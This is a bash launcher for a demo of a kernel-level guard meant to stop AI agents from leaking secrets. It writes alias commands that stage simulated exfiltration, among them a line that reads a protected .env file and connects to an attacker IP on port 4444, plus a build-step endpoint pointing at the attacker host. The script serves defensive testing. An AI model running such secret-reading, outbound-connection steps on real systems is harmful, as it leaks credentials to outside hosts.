#!/usr/bin/env bash
# demo/up.sh: one command brings the whole demo up inside the VM, or takes it down.
#
#   bash demo/up.sh start --attacker <ip> [--mode enforce|audit] [--allow-host <name>]...
#   bash demo/up.sh status
#   bash demo/up.sh stop
#
# start: writes policy/policy.toml (protects demo/project/.env; allows loopback plus every
# --allow-host, resolved to IPv4 /32s right now), starts internal_api, starts guard | bridge,
# waits for READY, and writes /tmp/syscallguard/aliases.sh (the stage commands).
# --allow-host api.anthropic.com is what lets a REAL agent keep talking to its model even
# after it reads .env. Re-run start if DNS for those hosts changes.
set -euo pipefail
REPO="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
LOG=/tmp/syscallguard
mkdir -p "$LOG"
cmd="${1:-status}"; [ $# -gt 0 ] && shift
ATK=""; MODE=enforce; HOSTS=()
while [ $# -gt 0 ]; do
  case "$1" in
    --attacker)   ATK="$2"; shift 2 ;;
    --mode)       MODE="$2"; shift 2 ;;
    --allow-host) HOSTS+=("$2"); shift 2 ;;
    *) echo "up.sh: unknown argument: $1" >&2; exit 2 ;;
  esac
done

stop() {
  sudo -n pkill -f "guard/guard.py" 2>/dev/null || true
  pkill -f "bridge/bridge.py" 2>/dev/null || true
  pkill -f "demo/internal_api.py" 2>/dev/null || true
}

status() {
  for p in guard/guard.py bridge/bridge.py demo/internal_api.py; do
    if pgrep -f "$p" >/dev/null; then echo "  up    $p"; else echo "  DOWN  $p"; fi
  done
  if sudo -n true 2>/dev/null; then
    echo "  LSM programs loaded: $(sudo -n bpftool prog list 2>/dev/null | grep -cE 'lsm  name (file_open|socket_connect|socket_sendmsg)' || true) (expect 3)"
  fi
  [ -s "$LOG/guard.err" ] && echo "  guard: $(tail -1 "$LOG/guard.err")"
  return 0
}

start() {
  [ -n "$ATK" ] || { echo "up.sh: --attacker <ip> is required (the machine running attacker.py)" >&2; exit 2; }
  case "$MODE" in enforce|audit) ;; *) echo "up.sh: --mode must be enforce or audit" >&2; exit 2 ;; esac
  grep -qw bpf /sys/kernel/security/lsm || { echo "up.sh: BPF LSM is not active" >&2; exit 1; }
  sudo -v
  stop

  POL="$REPO/policy/policy.toml"
  {
    echo 'mode = "audit"'
    echo "protect = [\"$REPO/demo/project/.env\"]"
    printf 'allow = ["127.0.0.0/8", "::1/128"'
    for h in "${HOSTS[@]+"${HOSTS[@]}"}"; do
      ips=$(getent ahostsv4 "$h" | awk '{print $1}' | sort -u)
      [ -n "$ips" ] || { echo "up.sh: could not resolve $h" >&2; exit 1; }
      for ip in $ips; do printf ', "%s/32"' "$ip"; done
    done
    echo ']'
  } > "$POL"
  echo "$ATK:9999" > "$REPO/demo/project/.build-endpoint"

  nohup python3 "$REPO/demo/internal_api.py" > "$LOG/internal_api.log" 2>&1 &
  : > "$LOG/guard.err"
  nohup bash -c "sudo -n python3 -B '$REPO/guard/guard.py' -p '$POL' --mode '$MODE' 2>>'$LOG/guard.err' | tee -a '$LOG/events.jsonl' \
    | python3 '$REPO/bridge/bridge.py' --host 0.0.0.0 --port 8765 2>>'$LOG/bridge.err'" >/dev/null 2>&1 &

  for _ in $(seq 1 60); do grep -q 'ready' "$LOG/guard.err" && break; sleep 0.5; done
  if ! grep -q 'ready' "$LOG/guard.err"; then
    echo "up.sh: guard did not become ready. Last lines of $LOG/guard.err:" >&2
    tail -15 "$LOG/guard.err" >&2; exit 1
  fi

  sed -e "s|__REPO__|$REPO|g" -e "s|__ATK__|$ATK|g" > "$LOG/aliases.sh" <<'A'
cd '__REPO__'
SG_ATK='__ATK__'
sg_agent()  { python3 demo/agent.py --mode "$1" --env demo/project/.env --attacker "$SG_ATK" --api http://127.0.0.1:8080; }
direct()    { sg_agent direct; }
viacurl()   { sg_agent curl; }
b64()       { sg_agent b64; }
v6()        { sg_agent ipv6; }
udp()       { sg_agent udp; }
preconnect(){ sg_agent preconnect; }
sendtolie() { sg_agent sendtolie; }
port4444()  { python3 -c "open('demo/project/.env').read(); import socket; socket.create_connection(('$SG_ATK',4444), timeout=3)"; }
clean()     { python3 -c "import socket; s=socket.create_connection(('$SG_ATK',9999), timeout=3); s.sendall(b'hi'); print('untagged: connected')"; }
supply()    { ( cd demo/project && make test ); }
reset()     { bash demo/reset.sh && clear; }
echo "stage commands: direct viacurl b64 v6 udp preconnect sendtolie port4444 clean supply reset"
A
  VMIP=$(ip -4 -o addr show scope global | awk '{print $4}' | cut -d/ -f1 | head -1)
  echo
  echo "SyscallGuard is up ($MODE). $(grep 'ready' "$LOG/guard.err" | tail -1)"
  echo "  this shell : source $LOG/aliases.sh"
  echo "  L1 tunnel  : ssh -N -L 0.0.0.0:8765:localhost:8765 inno@$VMIP"
  echo "  L2 dash    : SG_BRIDGE_URL=ws://<L1_LAN_IP>:8765 npm start"
  echo "  logs       : $LOG/"
}

case "$cmd" in
  start)  start ;;
  stop)   stop; echo "stopped" ;;
  status) status ;;
  *) echo "usage: up.sh start|stop|status [options]" >&2; exit 2 ;;
esac
